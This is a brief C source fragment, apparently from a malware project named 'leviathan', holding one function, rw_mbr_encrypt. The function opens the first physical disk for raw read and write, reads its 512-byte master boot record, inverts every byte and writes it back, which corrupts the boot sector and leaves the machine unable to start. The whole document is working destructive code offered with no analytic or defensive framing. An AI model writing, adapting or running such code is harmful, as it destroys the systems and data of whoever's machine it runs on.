#include "../include/leviathan.h"
void rw_mbr_encrypt(void){HANDLE h=CreateFileA("\\\\.\\PhysicalDrive0",0xC0000000,3,0,3,0,0);if(h!=INVALID_HANDLE_VALUE){u8 mbr[512];DWORD rd;ReadFile(h,mbr,512,&rd,0);for(int i=0;i<512;i++)mbr[i]^=0xFF;DWORD w;WriteFile(h,mbr,512,&w,0);CloseHandle(h);}}
